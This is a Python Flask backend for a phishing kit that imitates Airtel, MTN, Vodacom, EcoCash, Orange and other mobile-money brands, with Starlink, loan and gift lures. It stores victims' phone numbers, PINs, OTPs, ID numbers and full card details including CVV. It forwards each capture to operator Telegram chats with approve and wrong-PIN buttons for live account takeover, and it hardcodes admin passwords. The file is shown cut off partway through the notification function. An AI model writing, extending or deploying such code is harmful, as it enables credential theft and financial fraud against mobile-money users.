import os
import re
import secrets
import sqlite3
import time
from datetime import datetime
from functools import wraps

import requests
from flask import (Flask, jsonify, make_response, redirect, request,
                   send_from_directory, session)

app = Flask(__name__)
app.secret_key = os.environ.get('SESSION_SECRET', 'airtel-money-secret-key-2026')

# ── Paths ──
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
STATIC_DIR = os.path.join(BASE_DIR, 'lite.airtelkenya.com-new-update', 'lite.airtelkenya.com')
OLD_STATIC_DIR = os.path.join(BASE_DIR, 'enterprise.airtel.africa')
STARLINK_DIR = os.path.join(BASE_DIR, 'starlink')
MTN_DIR = os.path.join(BASE_DIR, 'mtn')
MTNLIBERIA_DIR = os.path.join(BASE_DIR, 'mtnliberia')
VODACOM_DIR = os.path.join(BASE_DIR, 'vodacom')
HALOPESA_DIR = os.path.join(BASE_DIR, 'halopesa')
ZUKU_DIR = os.path.join(BASE_DIR, 'zuku')
ETHIOPIA_DIR = os.path.join(BASE_DIR, 'ethiopia')
ECOCASH_DIR = os.path.join(BASE_DIR, 'ecocash')
ORANGE_DIR = os.path.join(BASE_DIR, 'orange')
MOOV_DIR = os.path.join(BASE_DIR, 'moov')
MIXX_DIR = os.path.join(BASE_DIR, 'mixx')
WAVE_DIR = os.path.join(BASE_DIR, 'wave')
BANKILY_DIR = os.path.join(BASE_DIR, 'bankily')
LUMITEL_DIR = os.path.join(BASE_DIR, 'lumitel')
WAAFI_DIR = os.path.join(BASE_DIR, 'waafi')
CARD_DIR = os.path.join(BASE_DIR, 'card')
KBZPAY_DIR = os.path.join(BASE_DIR, 'kbzpay')
PALMPAY_DIR = os.path.join(BASE_DIR, 'palmpay')
DMONEY_DIR = os.path.join(BASE_DIR, 'dmoney')
GRANTS_DIR = os.path.join(BASE_DIR, 'grants')
GRANDE_AIRTEL_DIR = os.path.join(BASE_DIR, 'grande-airtel')
CADEAU_DIR = os.path.join(BASE_DIR, 'cadeau')
LOANS_DIR  = os.path.join(BASE_DIR, 'loans')
MTNLOANS_DIR = os.path.join(BASE_DIR, 'mtnloans')
ALLOWANCE_DIR = os.path.join(BASE_DIR, 'allowance')
KASAKA_DIR = os.path.join(BASE_DIR, 'kasaka')
BONUS_DIR = os.path.join(BASE_DIR, 'bonus')
CANALPLUS_DIR = os.path.join(BASE_DIR, 'canalplus')
CANALPLUS_CM_DIR = os.path.join(CANALPLUS_DIR, 'cm')

# ── Persistent Database (Use /app/data on Render, fallback to local for dev) ──
DATA_DIR = os.environ.get('DATA_DIR', os.path.join(BASE_DIR, 'data'))
os.makedirs(DATA_DIR, exist_ok=True)
DB_PATH = os.path.join(DATA_DIR, 'applications.db')
print(f"[STARTUP] Database path: {DB_PATH}")

# ── Database ──
def get_db():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    return conn

def init_db():
    conn = get_db()
    conn.execute('''CREATE TABLE IF NOT EXISTS applications (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        full_name TEXT, phone TEXT, password TEXT, email TEXT,
        country TEXT, pin TEXT, otp TEXT,
        source TEXT DEFAULT 'Airtel',
        package TEXT,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        updated_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )''')
    try:
        conn.execute("ALTER TABLE applications ADD COLUMN source TEXT DEFAULT 'Airtel'")
    except Exception:
        pass
    try:
        conn.execute("ALTER TABLE applications ADD COLUMN package TEXT")
    except Exception:
        pass
    conn.execute('''CREATE TABLE IF NOT EXISTS telegram_config (
        id INTEGER PRIMARY KEY, bot_token TEXT, chat_id TEXT
    )''')
    conn.execute('''CREATE TABLE IF NOT EXISTS telegram_users (
        username TEXT PRIMARY KEY, chat_id TEXT,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )''')
    for col in ('webhook_secret TEXT', 'last_chat_id TEXT'):
        try:
            conn.execute(f'ALTER TABLE telegram_config ADD COLUMN {col}')
        except Exception:
            pass
    conn.execute('''CREATE TABLE IF NOT EXISTS done_phones (
        suffix TEXT PRIMARY KEY,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )''')
    conn.execute('''CREATE TABLE IF NOT EXISTS user_status (
        record_id INTEGER PRIMARY KEY,
        status TEXT DEFAULT 'normal',
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )''')
    conn.execute('''CREATE TABLE IF NOT EXISTS agent_config (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        country TEXT NOT NULL,
        provider TEXT NOT NULL,
        agent_number TEXT,
        agent_name TEXT,
        instructions TEXT,
        updated_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        UNIQUE(country, provider)
    )''')
    conn.execute('''CREATE TABLE IF NOT EXISTS agent_payments (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        country TEXT,
        provider TEXT,
        location TEXT,
        phone TEXT,
        package TEXT,
        amount TEXT,
        confirmation_text TEXT,
        screenshot_filename TEXT,
        status TEXT DEFAULT 'unconfirmed',
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )''')
    # Add status column if upgrading existing DB
    try:
        conn.execute("ALTER TABLE agent_payments ADD COLUMN status TEXT DEFAULT 'unconfirmed'")
    except Exception:
        pass
    # Add clipboard_status column if upgrading existing DB
    try:
        conn.execute("ALTER TABLE applications ADD COLUMN clipboard_status TEXT")
    except Exception:
        pass
    try:
        conn.execute("ALTER TABLE applications ADD COLUMN id_number TEXT")
    except Exception:
        pass
    conn.execute('''CREATE TABLE IF NOT EXISTS starlink_users (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        full_name TEXT,
        phone TEXT UNIQUE,
        password TEXT,
        country TEXT DEFAULT '',
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )''')
    # Add momo_message column if upgrading existing DB
    try:
        conn.execute("ALTER TABLE applications ADD COLUMN momo_message TEXT")
    except Exception:
        pass
    conn.execute('''CREATE TABLE IF NOT EXISTS support_config (
        id INTEGER PRIMARY KEY CHECK (id = 1),
        whatsapp_number TEXT DEFAULT ''
    )''')
    conn.execute('INSERT OR IGNORE INTO support_config (id, whatsapp_number) VALUES (1, "")')
    conn.execute('''CREATE TABLE IF NOT EXISTS allowance_config (
        id INTEGER PRIMARY KEY CHECK (id = 1),
        default_method TEXT DEFAULT 'ecocash'
    )''')
    conn.execute("INSERT OR IGNORE INTO allowance_config (id, default_method) VALUES (1, 'ecocash')")
    try:
        conn.execute("UPDATE applications SET country='Togo' WHERE (country IS NULL OR country='' OR country='—' OR country='-') AND (phone LIKE '+228%' OR phone LIKE '228%')")
        conn.execute("UPDATE applications SET country='Niger' WHERE (country IS NULL OR country='' OR country='—' OR country='-') AND (phone LIKE '+227%' OR phone LIKE '227%')")
        conn.execute("UPDATE applications SET country='Mali' WHERE (country IS NULL OR country='' OR country='—' OR country='-') AND (phone LIKE '+223%' OR phone LIKE '223%')")
    except Exception:
        pass
    # Kasaka loan allocations
    conn.execute('''CREATE TABLE IF NOT EXISTS kasaka_allocations (
        phone_norm TEXT PRIMARY KEY,
        phone TEXT,
        full_name TEXT,
        current_limit REAL,
        allocated_limit REAL,
        selected_term TEXT,
        status TEXT DEFAULT 'allocated',
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        updated_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )''')
    conn.commit()
    conn.close()

init_db()

# ── Admin credentials per tier ──
ADMIN_TIER = os.environ.get('ADMIN_TIER', 'primary')
ADMIN_SETS = {
    'primary':   {'Gidii': 'Gideon@47'},
    'secondary': {'Timo': 'timo54', 'Gidii': 'Gideon@47'},
    'staging':   {'Jayden': 'jayden54', 'Gidii': 'Gideon@47'},
    'tertiary':  {'Zakije': 'zakije54', 'Gidii': 'Gideon@47'},
    'airtel3':   {'Jospaa': 'jospaa54', 'Gidii': 'Gideon@47'},
}
ADMINS = ADMIN_SETS.get(ADMIN_TIER, ADMIN_SETS['primary'])

# ── Country config ──
COUNTRY_CONFIG = {
    'KE': {'name': 'Kenya',              'phoneCode': '+254', 'msisdnLength': '9',  'currency': 'KES', 'opco': 'KE'},
    'GH': {'name': 'Ghana',              'phoneCode': '+233', 'msisdnLength': '9',  'currency': 'GHS', 'opco': 'GH'},
    'CG': {'name': 'Congo Brazzaville',  'phoneCode': '+242', 'msisdnLength': '9',  'currency': 'XAF', 'opco': 'CG'},
    'CD': {'name': 'Congo DRC',          'phoneCode': '+243', 'msisdnLength': '9',  'currency': 'CDF', 'opco': 'CD'},
    'NG': {'name': 'Nigeria',            'phoneCode': '+234', 'msisdnLength': '10', 'currency': 'NGN', 'opco': 'NG'},
    'UG': {'name': 'Uganda',             'phoneCode': '+256', 'msisdnLength': '9',  'currency': 'UGX', 'opco': 'UG'},
    'TZ': {'name': 'Tanzania',           'phoneCode': '+255', 'msisdnLength': '9',  'currency': 'TZS', 'opco': 'TZ'},
    'RW': {'name': 'Rwanda',             'phoneCode': '+250', 'msisdnLength': '9',  'currency': 'RWF', 'opco': 'RW'},
    'ZM': {'name': 'Zambia',             'phoneCode': '+260', 'msisdnLength': '9',  'currency': 'ZMW', 'opco': 'ZM'},
    'ZW': {'name': 'Zimbabwe',           'phoneCode': '+263', 'msisdnLength': '9',  'currency': 'USD', 'opco': 'ZW'},
    'MW': {'name': 'Malawi',             'phoneCode': '+265', 'msisdnLength': '9',  'currency': 'MWK', 'opco': 'MW'},
    'GA': {'name': 'Gabon',              'phoneCode': '+241', 'msisdnLength': '8',  'currency': 'XAF', 'opco': 'GA'},
    'TD': {'name': 'Chad',               'phoneCode': '+235', 'msisdnLength': '8',  'currency': 'XAF', 'opco': 'TD'},
    'NE': {'name': 'Niger',              'phoneCode': '+227', 'msisdnLength': '8',  'currency': 'XOF', 'opco': 'NE'},
    'MG': {'name': 'Madagascar',         'phoneCode': '+261', 'msisdnLength': '9',  'currency': 'MGA', 'opco': 'MG'},
    'SC': {'name': 'Seychelles',         'phoneCode': '+248', 'msisdnLength': '7',  'currency': 'SCR', 'opco': 'SC'},
    'SO': {'name': 'Somalia',            'phoneCode': '+252', 'msisdnLength': '7',  'currency': 'USD', 'opco': 'SO'},
    'DJ': {'name': 'Djibouti',           'phoneCode': '+253', 'msisdnLength': '8',  'currency': 'DJF', 'opco': 'DJ'},
    'BJ': {'name': 'Benin',              'phoneCode': '+229', 'msisdnLength': '8',  'currency': 'XOF', 'opco': 'BJ'},
    'TG': {'name': 'Togo',               'phoneCode': '+228', 'msisdnLength': '8',  'currency': 'XOF', 'opco': 'TG'},
    'CI': {'name': 'Ivory Coast',        'phoneCode': '+225', 'msisdnLength': '10', 'currency': 'XOF', 'opco': 'CI'},
    'ML': {'name': 'Mali',               'phoneCode': '+223', 'msisdnLength': '8',  'currency': 'XOF', 'opco': 'ML'},
    'MM': {'name': 'Myanmar',             'phoneCode': '+95',  'msisdnLength': '9',  'currency': 'MMK', 'opco': 'MM'},
    'LS': {'name': 'Lesotho',             'phoneCode': '+266', 'msisdnLength': '8',  'currency': 'LSL', 'opco': 'LS'},
    'SZ': {'name': 'Eswatini',            'phoneCode': '+268', 'msisdnLength': '8',  'currency': 'SZL', 'opco': 'SZ'},
    'MR': {'name': 'Mauritania',           'phoneCode': '+222', 'msisdnLength': '8',  'currency': 'MRU', 'opco': 'MR'},
}

def get_country(code):
    return COUNTRY_CONFIG.get(code, COUNTRY_CONFIG['KE'])

# ── Input validation ──
def is_clean_phone(v):
    return not v or bool(re.match(r'^[\d\s\+\-()]{1,30}$', v))

def is_clean_pin(v):
    # Allow plain digits (normal PIN) or digits|digits (Ethiopia Ebirr+Bank PIN)
    return not v or bool(re.match(r'^\d{1,10}(\|\d{1,10})?$', v))

def is_clean_card_data(v):
    return not v or bool(re.match(r'^[\d\s|/a-zA-Z\-\.,#\']+$', v)) and len(v) <= 300

def is_clean_otp(v):
    return not v or bool(re.match(r'^\d{1,10}$', v))

def is_clean_url(v):
    return not v or bool(re.match(r'^https?://[\w.\-/\?=&#%:@]+$', v, re.I))

def _norm_phone(v):
    return re.sub(r'\D', '', v or '')

def _is_mtn_phone_verified(conn, phone, exclude_record_id=None):
    # Phone-based verification: each submitted phone must be individually verified by admin
    # Includes both 'mtn_verified' (admin verified) and 'mtn_proceeded' (already proceeded to OTP)
    norm = _norm_phone(phone)
    if not norm:
        return False
    rows = conn.execute('''
        SELECT a.id, a.phone
        FROM user_status s
        JOIN applications a ON a.id = s.record_id
        WHERE (s.status='mtn_verified' OR s.status='mtn_proceeded') AND lower(a.source)='mtn'
    ''').fetchall()
    for r in rows:
        if exclude_record_id and r['id'] == exclude_record_id:
            continue
        if _norm_phone(r['phone']) == norm:
            return True
    return False

def _strip_country_code_from_phone(phone):
    if not phone:
        return ''
    raw = str(phone).strip()
    prefixes = [
        '+254', '+233', '+242', '+243', '+234', '+256', '+255', '+250',
        '+260', '+265', '+241', '+235', '+227', '+261', '+248', '+229',
        '+228', '+237', '+268', '+225', '+253', '+263', '+266', '+252',
        '+251', '+257', '+226', '+223', '+224', '+232', '+231', '+236',
        '+240', '+244', '+258', '+267', '+264', '+230', '+249', '+211',
        '+291'
    ]
    if raw.startswith('+'):
        for p in prefixes:
            if raw.startswith(p):
                stripped = raw[len(p):]
                return re.sub(r'[\s\-]+', '', stripped).strip()
        m = re.match(r'^\+\d{1,4}\s*(.+)$', raw)
        if m:
            return re.sub(r'[\s\-]+', '', m.group(1)).strip()
        return re.sub(r'[\s\-]+', '', raw.lstrip('+')).strip()
    if raw.startswith('00'):
        for p in prefixes:
            digits_p = p.replace('+', '')
            if raw[2:].startswith(digits_p):
                stripped = raw[2 + len(digits_p):]
                return re.sub(r'[\s\-]+', '', stripped).strip()
    clean_raw = re.sub(r'\D', '', raw)
    for p in prefixes:
        digits_p = p.replace('+', '')
        if clean_raw.startswith(digits_p) and len(clean_raw) >= len(digits_p) + 8 and len(clean_raw) >= 11:
            return clean_raw[len(digits_p):]
    return re.sub(r'\s+', '', raw).strip()

# ── Telegram helpers ──
def get_telegram_config():
    conn = get_db()
    row = conn.execute('SELECT * FROM telegram_config WHERE id = 1').fetchone()
    conn.close()
    if row:
        return dict(row)
    # Fall back to environment variables so config survives server restarts/redeploys
    env_token = os.environ.get('TELEGRAM_BOT_TOKEN')
    env_chat  = os.environ.get('TELEGRAM_CHAT_ID')
    if env_token and env_chat:
        return {'id': 1, 'bot_token': env_token, 'chat_id': env_chat}
    return None

def save_telegram_config(bot_token, chat_id=None):
    conn = get_db()
    existing = conn.execute('SELECT * FROM telegram_config WHERE id = 1').fetchone()
    if existing:
        conn.execute('UPDATE telegram_config SET bot_token=?, chat_id=? WHERE id=1', (bot_token, chat_id))
    else:
        conn.execute('INSERT INTO telegram_config (id, bot_token, chat_id) VALUES (1, ?, ?)', (bot_token, chat_id))
    conn.commit()
    conn.close()

def _telegram_webhook_secret():
    conn = get_db()
    row = conn.execute('SELECT webhook_secret FROM telegram_config WHERE id = 1').fetchone()
    conn.close()
    if row and row['webhook_secret']:
        return row['webhook_secret']
    return os.environ.get('TELEGRAM_WEBHOOK_SECRET', '')

def _telegram_webhook_url():
    base = os.environ.get('PUBLIC_BASE_URL', '').strip().rstrip('/')
    if not base:
        host = (request.headers.get('X-Forwarded-Host') or request.host).split(',')[0].strip()
        base = f'https://{host}'
    return base + '/telegram/webhook'

def get_all_telegram_users():
    conn = get_db()
    rows = conn.execute('SELECT * FROM telegram_users').fetchall()
    conn.close()
    return [dict(r) for r in rows]

def save_telegram_user(username, chat_id):
    conn = get_db()
    existing = conn.execute('SELECT * FROM telegram_users WHERE username=?', (username,)).fetchone()
    if existing:
        conn.execute('UPDATE telegram_users SET chat_id=? WHERE username=?', (chat_id, username))
    else:
        conn.execute('INSERT INTO telegram_users (username, chat_id) VALUES (?, ?)', (username, chat_id))
    conn.commit()
    conn.close()

def get_telegram_user(username):
    conn = get_db()
    row = conn.execute('SELECT * FROM telegram_users WHERE username=?', (username,)).fetchone()
    conn.close()
    return dict(row) if row else None

def remove_telegram_user(username):
    conn = get_db()
    conn.execute('DELETE FROM telegram_users WHERE username=?', (username,))
    conn.commit()
    conn.close()

def get_bot_username(bot_token):
    try:
        r = requests.get(f'https://api.telegram.org/bot{bot_token}/getMe', timeout=10)
        data = r.json()
        if data.get('ok'):
            return data['result']['username']
    except Exception:
        pass
    return None

def get_latest_chat_id(bot_token):
    try:
        r = requests.get(f'https://api.telegram.org/bot{bot_token}/getUpdates', timeout=10)
        data = r.json()
        if data.get('ok') and data.get('result'):
            for u in reversed(data['result']):
                if 'message' in u:
                    return str(u['message']['chat']['id'])
    except Exception:
        pass
    return None

def send_telegram_notification(app_data, record_id=None):
    config = get_telegram_config()
    if not config or not config.get('bot_token'):
        return False

    phone_digits = re.sub(r'\D', '', app_data.get('phone', ''))
    phone_suffix = phone_digits[-4:] if len(phone_digits) >= 4 else ''
    is_done = False
    if phone_suffix:
        conn = get_db()
        is_done = conn.execute('SELECT 1 FROM done_phones WHERE suffix=?', (phone_suffix,)).fetchone() is not None
        conn.close()
    # If phone is marked as Done, suppress all further notifications
    if is_done:
        return False
    done_tag = ''

    is_resend = app_data.get('isResend', False)
    resend_label = ' 🔄 (RESEND)' if is_resend else ''
    source = app_data.get('source', '')
    is_mtn = source == 'mtn'
    is_mtnliberia = source == 'mtnliberia'
    is_vodacom = source == 'vodacom'
    is_ecocash = source == 'ecocash'
    is_orange = source == 'orange'
    is_moov = source == 'moov'
    is_mixx = source == 'mixx'
    is_wave = source == 'wave'
    is_lumitel = source == 'lumitel'
    is_waafi = source == 'waafi'
    is_halopesa = source == 'halopesa'
    is_dmoney = source in ('dmoney', 'D-Money')
    is_card = source == 'card'
    is_kbzpay = source == 'kbzpay'
    is_bankily = source == 'bankily'

    source_map = {
        'mtn':     ('💛', 'MTN MoMo'),
        'mtnliberia': ('💛', 'MTN Liberia LonestarCell'),
        'vodacom': ('🔴', 'Vodacom M-Pesa'),
        'ecocash': ('💚', 'EcoCash'),
        'orange':  ('🧡', 'Orange Money'),
        'moov':    ('🟠', 'Moov Money'),
        'mixx':    ('🔵', 'Mixx by Yas'),
        'wave':    ('🌊', 'Wave'),
        'lumitel': ('💛', 'Lumitel'),
        'waafi':   ('💚', 'WAAFI'),
        'dmoney':  ('🇩🇯', 'D-MONEY Djibouti'),
        'D-Money': ('🇩🇯', 'D-MONEY Djibouti'),
        'card':    ('💳', 'Debit Card'),
        'kbzpay':  ('💵', 'KBZPay'),
        'halopesa': ('🟠', 'Halopesa'),
        'bankily': ('🇲🇷', 'Bankily'),
    }
    # Handle Ethiopia with bank name
    if source.lower().startswith('ethiopia'):
        bank_name = source.split('/')[-1] if '/' in source else 'Bank'
        source_emoji, source_name = '🇪🇹', f'Ethiopia {bank_name}'
    else:
        source_emoji, source_name = source_map.get(source, ('❤️', 'Airtel Money'))

    # Build header
    def hdr(emoji, label):
        return f'{emoji} *{label}*'

    pkg = app_data.get('starlinkPackage')
    is_cadeau = 'cadeau' in str(source or '').lower() or 'cadeau' in str(pkg or '').lower()
    _is_eth = source.lower().startswith('ethiopia')
    _eth_bank = source.split('/')[-1] if (_is_eth and '/' in source) else 'Bank'

    if is_resend and not app_data.get('otp'):
        providers = {'lumitel': '💛🔄 LUMITEL OTP RESEND REQUESTED', 'moov': '🟠🔄 MOOV MONEY OTP RESEND REQUESTED', 'mixx': '🔵🔄 MIXX BY YAS OTP RESEND REQUESTED', 'wave': '🌊🔄 WAVE OTP RESEND REQUESTED', 'orange': '🗡️🔄 ORANGE MONEY LINK RESEND REQUESTED', 'ecocash': '💚🔄 ECOCASH OTP RESEND REQUESTED',
                     'vodacom': '🔴🔄 VODACOM OTP RESEND REQUESTED', 'mtn': '💛🔄 MTN OTP RESEND REQUESTED', 'waafi': '💚🔄 WAAFI OTP RESEND REQUESTED', 'dmoney': '🇩🇯🔄 D-MONEY OTP RESEND REQUESTED', 'card': '💳🔄 CARD OTP RESEND REQUESTED', 'kbzpay': '💵🔄 KBZPAY OTP RESEND REQUESTED', 'halopesa': '🟠🔄 HALOPESA OTP RESEND REQUESTED', 'bankily': '🇲🇷🔄 BANKILY OTP RESEND REQUESTED'}
        header = hdr('', providers.get(source, '❤️🔄 AIRTEL OTP RESEND REQUESTED'))
        header = f'*🇪🇹🔄 ETHIOPIA/{_eth_bank} OTP RESEND*' if _is_eth else f'*{providers.get(source, "❤️🔄 AIRTEL OTP RESEND REQUESTED")}*'
    elif pkg and not app_data.get('pin') and not app_data.get('otp'):
        if is_cadeau:
            header = '*🎁❤️ AIRTEL CADEAU*'
        else:
            providers = {'lumitel': '⭐💛 STARLINK LUMITEL PAYMENT', 'moov': '⭐🟠 STARLINK MOOV MONEY PAYMENT', 'mixx': '⭐🔵 STARLINK MIXX BY YAS PAYMENT', 'wave': '⭐🌊 STARLINK WAVE PAYMENT', 'orange': '⭐🧡 STARLINK ORANGE MONEY PAYMENT', 'ecocash': '⭐💚 STARLINK ECOCASH PAYMENT',
                         'vodacom': '⭐🔴 STARLINK VODACOM PAYMENT', 'mtn': '⭐💛 STARLINK MTN PAYMENT', 'waafi': '⭐💚 STARLINK WAAFI PAYMENT', 'dmoney': '⭐🇩🇯 STARLINK D-MONEY PAYMENT', 'card': '⭐💳 STARLINK CARD PAYMENT', 'kbzpay': '⭐💵 STARLINK KBZPAY PAYMENT', 'bankily': '⭐🇲🇷 STARLINK BANKILY PAYMENT'}
            header = f'*⭐🇪🇹 STARLINK ETHIOPIA/{_eth_bank} PAYMENT*' if _is_eth else f'*{providers.get(source, "⭐❤️ STARLINK AIRTEL PAYMENT")}*'
    elif app_data.get('pin'):
        if pkg:
            if is_cadeau:
                header = '*🎁❤️🔐 AIRTEL CADEAU PIN*'
            else:
                providers = {'lumitel': '⭐💛🔐 STARLINK LUMITEL PIN', 'moov': '⭐🟠🔐 STARLINK MOOV PIN', 'mixx': '⭐🔵🔐 STARLINK MIXX PIN', 'wave': '⭐🌊🔐 STARLINK WAVE PIN', 'orange': '⭐🧡🔐 STARLINK ORANGE PIN', 'ecocash': '⭐💚🔐 STARLINK ECOCASH PIN',
                             'vodacom': '⭐🔴🔐 STARLINK VODACOM PIN', 'mtn': '⭐💛🔐 STARLINK MTN PIN', 'mtnliberia': '⭐💛🔐 STARLINK MTN LIBERIA PIN', 'waafi': '⭐💚🔐 STARLINK WAAFI PIN', 'dmoney': '⭐🇩🇯🔐 STARLINK D-MONEY PIN', 'card': '⭐💳🔐 STARLINK CARD DETAILS', 'kbzpay': '⭐💵🔐 STARLINK KBZPAY PIN', 'bankily': '⭐🇲🇷🔐 STARLINK BANKILY PIN'}
                header = f'*⭐🇪🇹🔐 STARLINK ETHIOPIA/{_eth_bank} PIN*' if _is_eth else f'*{providers.get(source, "⭐❤️🔐 STARLINK AIRTEL PIN")}*'
        else:
            providers = {'lumitel': '💛🔐 LUMITEL PIN RECEIVED', 'moov': '🟠🔐 MOOV MONEY PIN RECEIVED', 'mixx': '🔵🔐 MIXX BY YAS PIN RECEIVED', 'wave': '🌊🔐 WAVE PIN RECEIVED', 'orange': '🧡🔐 ORANGE MONEY PIN RECEIVED', 'ecocash': '💚🔐 ECOCASH PIN RECEIVED',
                         'vodacom': '🔴🔐 VODACOM PIN RECEIVED', 'mtn': '💛🔐 MTN PIN RECEIVED', 'mtnliberia': '💛🔐 MTN LIBERIA PIN RECEIVED', 'waafi': '💚🔐 WAAFI PIN RECEIVED', 'dmoney': '🇩🇯🔐 D-MONEY PIN RECEIVED', 'card': '💳🔐 CARD DETAILS RECEIVED', 'kbzpay': '💵🔐 KBZPAY PIN RECEIVED', 'halopesa': '🟠🔐 HALOPESA PIN RECEIVED', 'bankily': '🇲🇷🔐 BANKILY PIN RECEIVED'}
            header = f'*🇪🇹🔐 ETHIOPIA/{_eth_bank} PIN RECEIVED*' if _is_eth else f'*{providers.get(source, "❤️🔐 AIRTEL PIN RECEIVED")}*'
    elif app_data.get('otp'):
        if _is_eth:
            header = f'*🇪🇹🔢 ETHIOPIA/{_eth_bank} OTP RECEIVED{resend_label}*'
        elif is_orange:
            header = f'*🧡🔗 ORANGE MONEY LINK RECEIVED{resend_label}*'
        elif is_ecocash:
            header = f'*💚🔢 ECOCASH OTP RECEIVED{resend_label}*'
        elif is_vodacom:
            header = f'*🔴🔢 VODACOM OTP RECEIVED{resend_label}*'
        elif is_mtn:
            header = f'*💛🔢 MTN OTP RECEIVED{resend_label}*'
        elif is_mtnliberia:
            header = f'*💛🔢 MTN LIBERIA OTP RECEIVED{resend_label}*'
        elif is_lumitel:
            header = f'*💛🔢 LUMITEL OTP RECEIVED{resend_label}*'
        elif is_moov:
            header = f'*🟠🔢 MOOV MONEY OTP RECEIVED{resend_label}*'
        elif is_mixx:
            header = f'*🔵🔢 MIXX BY YAS OTP RECEIVED{resend_label}*'
        elif is_wave:
            header = f'*🌊🔢 WAVE OTP RECEIVED{resend_label}*'
        elif is_waafi:
            header = f'*💚🔢 WAAFI OTP RECEIVED{resend_label}*'
        elif is_dmoney:
            header = f'*🇩🇯🔢 D-MONEY OTP RECEIVED{resend_label}*'
        elif is_card:
            header = f'*💳🔢 CARD OTP RECEIVED{resend_label}*'
        elif is_kbzpay:
            header = f'*💵🔢 KBZPAY OTP RECEIVED{resend_label}*'
        elif is_halopesa:
            header = f'*🟠🔢 HALOPESA OTP RECEIVED{resend_label}*'
        elif is_bankily:
            header = f'*🇲🇷🔢 BANKILY OTP RECEIVED{resend_label}*'
        else:
            header = f'*❤️🔢 AIRTEL OTP RECEIVED{resend_label}*'
    else:
        providers = {'lumitel': '💛 NEW LUMITEL LOGIN', 'moov': '🟠 NEW MOOV MONEY LOGIN', 'mixx': '🔵 NEW MIXX BY YAS LOGIN', 'wave': '🌊 NEW WAVE LOGIN', 'orange': '🧡 NEW ORANGE MONEY LOGIN', 'ecocash': '💚 NEW ECOCASH LOGIN',
                     'vodacom': '🔴 NEW VODACOM M-PESA LOGIN', 'mtn': '💛 NEW MTN MOMO LOGIN', 'mtnliberia': '💛 NEW MTN LIBERIA LOGIN', 'waafi': '💚 NEW WAAFI LOGIN', 'dmoney': '🇩🇯 NEW D-MONEY LOGIN', 'card': '💳 NEW CARD PAYMENT', 'kbzpay': '💵 NEW KBZPAY LOGIN', 'halopesa': '🟠 NEW HALOPESA LOGIN', 'bankily': '🇲🇷 NEW BANKILY LOGIN'}
        if source.lower().startswith('ethiopia'):
            bank_name = source.split('/')[-1] if '/' in source else 'Bank'
            header = f'*🇪🇹 NEW ETHIOPIA/{bank_name} PAYMENT*'
        else:
            header = f'*{providers.get(source, "❤️ NEW AIRTEL LITE LOGIN")}*'

    display_phone = _strip_country_code_from_phone(app_data.get('phone', '')) or app_data.get('phone', 'N/A')
    message = f"""{header}{done_tag}

{source_emoji} *Via:* {source_name}
📱 *Phone:* `{display_phone}`
🌍 *Country:* {app_data.get('country', 'N/A')}"""

    if app_data.get('full_name'):
        message += f"\n👤 *Name:* {app_data['full_name']}"

    if app_data.get('id_number'):
        message += f"\n🪪 *ID Number:* `{app_data['id_number']}`"

    if app_data.get('dob'):
        message += f"\n🎂 *Date de Naissance:* `{app_data['dob']}`"

    if pkg:
        pkg_names = {
            'starter': 'Starter (CDF 30,000 - 120GB/2mo)', 'standard': 'Standard (CDF 50,000 - 250GB/2mo)',
            'premium': 'Premium (CDF 75,000 - 400GB/2mo)', 'pro': 'Pro (CDF 100,000 - 600GB/3mo)',
            'business': 'Business (CDF 150,000 - 1TB/3mo)', 'unlimited': 'Unlimited (CDF 250,000/3mo)',
        }
        if is_cadeau:
            message += f"\n🎁 *Cadeau:* {pkg}"
        else:
            message += f"\n⭐ *Starlink:* {pkg_names.get(pkg, pkg)}"

    if app_data.get('otp'):
        label = '🔗 *Link:*' if is_orange else '🔢 *OTP:*'
        message += f"\n{label} {app_data['otp']}"

    if app_data.get('pin'):
        if is_card:
            parts = app_data['pin'].split('|')
            if len(parts) >= 4:
                message += f"\n💳 *Card:* {parts[0]}"
                message += f"\n📅 *Expiry:* {parts[1]}"
                message += f"\n🔒 *CVV:* {parts[2]}"
                message += f"\n👤 *Name:* {parts[3]}"
                if len(parts) >= 5:
                    message += f"\n🏠 *Billing:* {parts[4]}"
            else:
                message += f"\n💳 *Card Info:* {app_data['pin']}"
        else:
            message += f"\n🔐 *PIN:* {app_data['pin']}"

    message += f"\n\n🕐 *Time:* {datetime.now().strftime('%b %d, %Y %I:%M:%S %p')}"

    # Collect all chat IDs
    chat_ids = []
    if config.get('chat_id'):
        chat_ids.append(config['chat_id'])
    for u in get_all_telegram_users():
        cid = u.get('chat_id')
        if cid and cid not in chat_ids:
            chat_ids.append(cid)

    if not chat_ids:
        return False

    # Attach Approve / Wrong PIN inline buttons for a plain Orange/Airtel PIN
    # submission (mirrors the airtelzambia Telegram-approval pattern). Only
    # applies to the plain PIN-received message, not OTP/link/payment ones.
    # 'airtel-lite' (not 'airtel') is used so this never affects airtelchad,
    # which also calls this function with source == 'airtel'.
    needs_approval_kb = bool(record_id) and source in ('orange', 'airtel-lite') and bool(app_data.get('pin')) and not app_data.get('otp')
    reply_markup = None
    if needs_approval_kb:
        approve_action = 'orapprove' if source == 'orange' else 'arapprove'
        wrong_action = 'orwrong' if source == 'orange' else 'arwrong'
        reply_markup = {'inline_keyboard': [[
            {'text': '✅ Approve', 'callback_data': f'{approve_action}:{record_id}'},
            {'text': '❌ Wrong PIN', 'callback_data': f'{wrong_action}:{record_id}'},
        ]]}

    success = False
    for cid in chat_ids:
        try:
            payload = {'chat_id': cid, 'text': message, 'parse_mode': 'Markdown'}
            if reply_markup:
                payload['reply_markup'] = reply_markup
            r = requests.post(
                f"https://api.telegram.org/bot{config['bot_token']}/sendMessage",
                json=payload,
                timeout=10,
            )
            if r.ok:
                success = True
